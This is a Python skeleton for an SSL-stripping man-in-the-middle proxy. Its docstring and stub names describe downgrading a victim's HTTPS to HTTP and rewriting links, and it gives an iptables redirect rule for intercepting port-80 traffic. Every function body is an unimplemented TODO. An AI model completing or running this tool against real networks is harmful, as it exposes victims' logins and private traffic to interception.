"""SSL strip - downgrade the victim's HTTPS to HTTP while we're MITM.

Catch the victim's plaintext HTTP, fetch the real page over HTTPS ourselves,
rewrite https:// -> http:// in the body + Location so it never upgrades.
Only works if the victim starts on http://.

Setup: iptables -t nat -I PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080
"""
import re
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

LISTEN_PORT = 8080
HTTPS_RE = re.compile(rb"https://")


def strip_https(body):
    # TODO: replace https:// with http:// in body
    pass


def fetch_upstream(host, path, method, headers, body=None):
    # TODO: make request to the server over HTTPS, return the response
    pass


class StripProxy(BaseHTTPRequestHandler):
    def do_GET(self):
        # TODO: fetch_upstream over https, strip Location + body, send over http
        pass

    def do_POST(self):
        # TODO: same as GET but forward the request body
        pass


def start_proxy(listen_port=LISTEN_PORT):
    # TODO: serve StripProxy on listen_port (ThreadingHTTPServer)
    pass


def run():
    # TODO: add the iptables REDIRECT rule, start_proxy(), remove rule on exit
    start_proxy()


if __name__ == "__main__":
    run()
